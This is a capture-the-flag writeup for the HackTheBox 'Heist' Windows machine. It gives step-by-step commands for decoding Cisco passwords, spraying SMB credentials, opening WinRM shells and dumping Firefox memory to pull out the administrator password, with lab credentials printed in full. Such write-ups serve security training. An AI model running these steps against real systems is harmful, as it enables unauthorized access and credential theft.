---
title: "Heist HackTheBox Writeup: Cisco Credentials and Firefox Memory"
description: >-
  Heist HackTheBox Easy Windows machine writeup covering Cisco password
  recovery, credential spraying, WinRM access, and Firefox memory analysis.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Heist

{% embed url="https://app.hackthebox.com/machines/Heist?" %}

{% hint style="warning" %}
**Skills:**

* Web enumeration with Gobuster
* Cisco Type 5 and Type 7 password recovery
* Credential validation with NetExec
* WinRM access with Evil-WinRM
* Process memory analysis with ProcDump
{% endhint %}

## Reconnaissance

### Workspace setup

Create folders for scan results, discovered content, scripts, and exploits.

```bash
mkdir -p {nmap,content,script,exploit}
```

<figure><img src="../../.gitbook/assets/image (1608).png" alt=""><figcaption></figcaption></figure>

### Port discovery

Run a full TCP scan to identify open ports.

```bash
sudo nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.6.90 -oG allPorts
```

The scan exposes HTTP, RPC, SMB, WinRM, and a dynamic RPC port.

<figure><img src="../../.gitbook/assets/image (1622).png" alt=""><figcaption></figcaption></figure>

Perform a targeted version scan against the discovered services.

```bash
sudo nmap -sCV -p80,135,445,5985,49669 10.129.6.90 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (1623).png" alt=""><figcaption></figcaption></figure>

### Web enumeration

Port `80` hosts a login panel.

<figure><img src="../../.gitbook/assets/image (1626).png" alt=""><figcaption></figcaption></figure>

Enumerate PHP endpoints with Gobuster.

```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.6.90/ -x php -t 100
```

<figure><img src="../../.gitbook/assets/image (1629).png" alt=""><figcaption></figcaption></figure>

The scan reveals pages including `issues.php`, `login.php`, and `attachments.php`.

The `issues.php` page contains a ticket from Hazard to Support. It mentions a faulty Cisco configuration.

The ticket also exposes the `hazard` and `support` usernames.

<figure><img src="../../.gitbook/assets/image (1631).png" alt=""><figcaption></figcaption></figure>

The attachment contains the Cisco configuration.

```wasm
version 12.2
no service pad
service password-encryption
!
isdn switch-type basic-5ess
!
hostname ios-1
!
security passwords min-length 12
enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91
!
username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
!
!
ip ssh authentication-retries 5
ip ssh version 2
!
!
router bgp 100
 synchronization
 bgp log-neighbor-changes
 bgp dampening
 network 192.168.0.0Â mask 300.255.255.0
 timers bgp 3 9
 redistribute connected
!
ip classless
ip route 0.0.0.0 0.0.0.0 192.168.0.1
!
!
access-list 101 permit ip any any
dialer-list 1 protocol ip list 101
!
no ip http server
no ip http secure-server
!
line vty 0 4
 session-timeout 60002375012182C1A1D751618034F36415408
 authorization exec SSH
 transport input ssh
```

The configuration contains an `enable secret` hash and two Cisco Type 7 passwords.

```bash
$1$pdQG$o8nrSzsGXeaduXrjlvKc91
```

Cracking the Type 5 hash recovers `stealth1agent`.

<figure><img src="../../.gitbook/assets/image (1642).png" alt=""><figcaption></figcaption></figure>

Validate the recovered password against SMB. It works for `hazard`.

```bash
nxc smb 10.129.6.90 -u 'hazard' -p 'stealth1agent' --shares
```

<figure><img src="../../.gitbook/assets/image (1653).png" alt=""><figcaption></figcaption></figure>

Attempt a WinRM session with the same credentials.

```wasm
evil-winrm -u "hazard" -p "stealth1agent" -i "10.129.6.90"
```

The connection fails because `hazard` lacks WinRM access.

<figure><img src="../../.gitbook/assets/image (1655).png" alt=""><figcaption></figcaption></figure>

### User enumeration

Use RID brute forcing to enumerate local users.

{% code overflow="wrap" %}
```bash
netexec smb 10.129.6.90 -u "hazard" -p "stealth1agent" --rid-brute
```
{% endcode %}

This returns the following users:

* Hazard
* Support
* Chase
* Jason

### Cisco Type 7 password recovery

Recover the remaining encrypted passwords from the configuration.

```
username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
```

Use a Cisco Type 7 decoder to decrypt both values.

{% embed url="https://password7decrypt.com/" %}

The decrypted passwords are:

* $uperP@ssword
* Q4)sJu\Y8qz\*A3?d

<figure><img src="../../.gitbook/assets/image (1660).png" alt=""><figcaption></figcaption></figure>

Create a list of candidate users.

{% code overflow="wrap" %}
```bash
Support
Chase
Jason
```
{% endcode %}

Create a password list.

{% code overflow="wrap" %}
```bash
$uperP@ssword
Q4)sJu\Y8qz*A3?d
```
{% endcode %}

Test each user and password combination through SMB.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.6.90 -u users.txt -p passwords.txt
```
{% endcode %}

The results identify valid credentials for `Chase`:

* Chase
* Q4)sJu\Y8qz\*A3?d

<figure><img src="../../.gitbook/assets/image (1668).png" alt=""><figcaption></figcaption></figure>

### Initial access

Connect as `Chase` through WinRM.

{% code overflow="wrap" %}
```bash
evil-winrm -u 'Chase' -p 'Q4)sJu\Y8qz*A3?d' -i "10.129.6.90" 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1669).png" alt=""><figcaption></figcaption></figure>

Retrieve the user flag.

<figure><img src="../../.gitbook/assets/image (1673).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

Run `ps` and notice that Firefox is running.

```bash
ps
```

<figure><img src="../../.gitbook/assets/image (6).png" alt=""><figcaption></figcaption></figure>

An active browser process may contain credentials in memory.

Use ProcDump to capture the Firefox process memory.

```bash
wget https://download.sysinternals.com/files/Procdump.zip
```

{% embed url="https://download.sysinternals.com/files/Procdump.zip" %}

<figure><img src="../../.gitbook/assets/image (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Upload `procdump64.exe` to the target.

```bash
upload /workspace/procdump64.exe
```

<figure><img src="../../.gitbook/assets/image (2) (1) (1).png" alt=""><figcaption></figcaption></figure>

Dump the Firefox process.

```bash
.\procdump64.exe -accepteula -ma 3092 firefox_debug.dmp
```

<figure><img src="../../.gitbook/assets/image (3) (1).png" alt=""><figcaption></figcaption></figure>

Download the memory dump for local analysis.

```bash
download "C:/Users/Chase/Documents/firefox_debug.dmp" /workspace/firefox_debug.dmp
```

The download takes time because the dump is large.

<figure><img src="../../.gitbook/assets/image (4) (1).png" alt=""><figcaption></figcaption></figure>

Search the dump strings for password-related values instead of waiting for a full review.

```bash
strings firefox_debug.dmp | grep password
```

This reveals credentials for the administrative account.

```bash
admin@support.htb&login_password=4dD!5}x/re8]FBuZ
```

<figure><img src="../../.gitbook/assets/image (5) (1).png" alt=""><figcaption></figcaption></figure>

Validate the recovered password against SMB.

```bash
nxc smb 10.129.6.90 -u "Administrator" -p "4dD!5}x/re8]FBuZ"
```

<figure><img src="../../.gitbook/assets/image (1683).png" alt=""><figcaption></figcaption></figure>

### Administrator access

Connect through WinRM as `Administrator`.

{% code overflow="wrap" %}
```bash
evil-winrm -i '10.129.6.90' -u 'Administrator' -p '4dD!5}x/re8]FBuZ'
```
{% endcode %}

The session has administrator privileges.

<figure><img src="../../.gitbook/assets/image (1685).png" alt=""><figcaption></figcaption></figure>

Retrieve the root flag.

<figure><img src="../../.gitbook/assets/image (1689).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1690).png" alt="" width="546"><figcaption></figcaption></figure>
